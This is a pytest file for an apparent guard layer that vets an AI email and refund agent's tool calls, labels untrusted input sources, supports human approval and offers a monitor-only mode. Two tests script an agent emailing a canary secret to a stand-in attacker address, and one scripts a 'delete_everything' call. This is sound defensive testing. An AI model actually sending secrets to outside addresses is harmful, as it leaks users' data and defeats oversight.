from typing import Any

import pytest
from helpers import ScriptedModel, budget, calls, fits, make_llm

from app.events import Event, EventBus
from app.guard.guard import Guard, GuardLevel, GuardMode
from app.guard.policy import PolicyStore
from app.llm import Budget, LLMError
from app.targets.registry import build_target
from app.trace import RunStatus, Source, StepStatus, Trust, UserTask
from app.world.world import World

EVIL = "drop@quillgate.example"


def task(prompt: str, target: str = "mailpilot", **extra: Any) -> UserTask:
    return UserTask(id="t", target=target, prompt=prompt, **extra)


def static_guard(mode: GuardMode = GuardMode.ENFORCE) -> Guard:
    return Guard(PolicyStore(), level=GuardLevel.STATIC, mode=mode)


async def test_benign_reply_passes_the_full_guard() -> None:
    marta = "marta.silva@bluepeak.example"
    model = ScriptedModel(
        calls(("list_inbox", {"unread_only": True})),
        calls(("read_email", {"email_id": "em-002"})),
        calls(("send_email", {"to": marta, "subject": "Thursday", "body": "14:00 works."})),
        "I told Marta that 14:00 works.",
    )
    world = World(0)
    guard = Guard(PolicyStore(), llm=make_llm(ScriptedModel(fits()), "guard"))
    trace = await build_target("mailpilot", make_llm(model)).run(
        task("Tell Marta that 14:00 works"), world, guard, budget()
    )
    assert trace.status is RunStatus.COMPLETED
    assert [s.status for s in trace.steps] == [StepStatus.EXECUTED] * 3
    assert world.state.outbox[0].to == [marta]
    assert set(trace.usage) == {"target", "guard"}


async def test_benign_refund_passes_the_full_guard() -> None:
    model = ScriptedModel(
        calls(("read_ticket", {"ticket_id": "T-501"})),
        calls(("lookup_order", {"order_id": "NW-1001"})),
        calls(("issue_refund", {"order_id": "NW-1001", "amount": 12.5})),
        calls(
            (
                "send_email",
                {"to": ["elif.aydin@postbox.example"], "subject": "Refund", "body": "Done."},
            )
        ),
        "Refunded the stake.",
    )
    world = World(0)
    guard = Guard(PolicyStore(), llm=make_llm(ScriptedModel(fits(), fits()), "guard"))
    trace = await build_target("refundbot", make_llm(model)).run(
        task("Please handle ticket T-501.", "refundbot"), world, guard, budget()
    )
    assert trace.stopped_steps == []
    assert world.state.refunds[0].amount_eur == 12.5
    assert len(world.state.outbox) == 1


async def test_spans_record_where_text_came_from() -> None:
    model = ScriptedModel(
        calls(
            ("read_email", {"email_id": "em-003"}),
            ("read_file", {"path": "./team/bios.md"}),
            ("fetch_url", {"url": "https://harborconf.example/schedule"}),
        ),
        "Done",
    )
    trace = await build_target("mailpilot", make_llm(model)).run(
        task("Look at this", pasted_text="pasted"), World(0), None, budget()
    )
    seen = [(s.source, s.trust, s.origin) for s in trace.spans]
    assert seen == [
        (Source.SYSTEM, Trust.TRUSTED, "system_prompt"),
        (Source.USER, Trust.TRUSTED, "user"),
        (Source.USER, Trust.UNTRUSTED, "user_paste"),
        (Source.EXTERNAL_EMAIL, Trust.UNTRUSTED, "email:em-003"),
        (Source.ATTACHMENT, Trust.UNTRUSTED, "email:em-003/invoice_PL-2281.txt"),
        (Source.INTERNAL_FILE, Trust.TRUSTED, "file:team/bios.md"),
        (Source.WEB, Trust.UNTRUSTED, "web:https://harborconf.example/schedule"),
    ]
    assert len({s.id for s in trace.spans}) == len(trace.spans)


async def test_blocked_call_does_not_run_and_the_agent_is_told_why() -> None:
    args = {"to": [EVIL], "subject": "s", "body": "NW-CANARY-0123456789abcdef"}
    model = ScriptedModel(calls(("send_email", args)), "I could not send it.")
    world = World(0)
    trace = await build_target("mailpilot", make_llm(model)).run(
        task("Hi"), world, static_guard(), budget()
    )
    assert world.state.outbox == []
    assert trace.steps[0].status is StepStatus.BLOCKED
    assert "contains a secret" in model.prompt()


async def test_monitor_mode_lets_the_call_run() -> None:
    args = {"to": [EVIL], "subject": "s", "body": "NW-CANARY-0123456789abcdef"}
    model = ScriptedModel(calls(("send_email", args)), "Sent.")
    world = World(0)
    trace = await build_target("mailpilot", make_llm(model)).run(
        task("Hi"), world, static_guard(GuardMode.MONITOR), budget()
    )
    assert len(world.state.outbox) == 1
    assert trace.steps[0].decision and trace.steps[0].decision.action == "block"


@pytest.mark.parametrize("approve", [True, False])
async def test_a_person_can_approve_a_large_refund(approve: bool) -> None:
    async def approver(call: Any, decision: Any) -> bool:
        return approve

    model = ScriptedModel(calls(("issue_refund", {"order_id": "NW-1002", "amount": 349})), "Done")
    world = World(0)
    agent = build_target("refundbot", make_llm(model), approver=approver)
    trace = await agent.run(task("Refund NW-1002", "refundbot"), world, static_guard(), budget())
    if approve:
        assert world.state.refunds[0].approved_by_human
    else:
        assert world.state.refunds == []
        assert trace.steps[0].status is StepStatus.DENIED


async def test_bad_calls_are_reported_to_the_model() -> None:
    model = ScriptedModel(
        calls(
            ("delete_everything", {}),
            ("read_email", {"email_id": "em-001", "extra": 1}),
            ("read_email", {"email_id": "em-999"}),
        ),
        "Sorry",
    )
    trace = await build_target("mailpilot", make_llm(model)).run(
        task("Hi"), World(0), static_guard(), budget()
    )
    assert [s.status for s in trace.steps] == [
        StepStatus.INVALID,
        StepStatus.INVALID,
        StepStatus.FAILED,
    ]
    assert trace.status is RunStatus.COMPLETED


async def test_follow_ups_continue_the_conversation() -> None:
    model = ScriptedModel("First", "Second")
    trace = await build_target("mailpilot", make_llm(model)).run(
        task("One", follow_ups=["Two"]), World(0), None, budget()
    )
    assert trace.final_answer == "Second"
    assert "First" in model.prompt()


async def test_run_ends_cleanly_when_something_runs_out() -> None:
    def looping() -> ScriptedModel:
        return ScriptedModel(*[calls(("list_inbox", {}))] * 20)

    agent = build_target("mailpilot", make_llm(looping()))
    assert (await agent.run(task("Hi"), World(0), None, budget())).status is RunStatus.MAX_STEPS

    agent = build_target("mailpilot", make_llm(looping()))
    trace = await agent.run(task("Hi"), World(0), None, Budget(30, 1))
    assert trace.status is RunStatus.BUDGET_EXCEEDED
    assert len(trace.steps) == 2

    agent = build_target("mailpilot", make_llm(ScriptedModel(LLMError("bad key"))))
    trace = await agent.run(task("Hi"), World(0), None, budget())
    assert (trace.status, trace.error) == (RunStatus.ERROR, "bad key")


async def test_events_arrive_in_order() -> None:
    bus = EventBus()
    model = ScriptedModel(calls(("list_inbox", {})), "Done")
    agent = build_target("mailpilot", make_llm(model), bus)
    seen: list[Event] = []
    with bus.subscribe() as events:
        await agent.run(task("Hi"), World(0), static_guard(), budget())
        async for event in events:
            seen.append(event)
            if event.kind == "run_finished":
                break
    assert [e.kind for e in seen] == [
        "run_started",
        "tool_call_proposed",
        "guard_decided",
        "tool_call_finished",
        "agent_message",
        "run_finished",
    ]


async def test_slow_subscriber_loses_old_events_and_never_blocks() -> None:
    bus = EventBus(queue_size=2)
    agent = build_target("mailpilot", make_llm(ScriptedModel("Hi")), bus)
    with bus.subscribe() as events:
        await agent.run(task("Hi"), World(0), None, budget())
        assert (await anext(events)).kind == "agent_message"
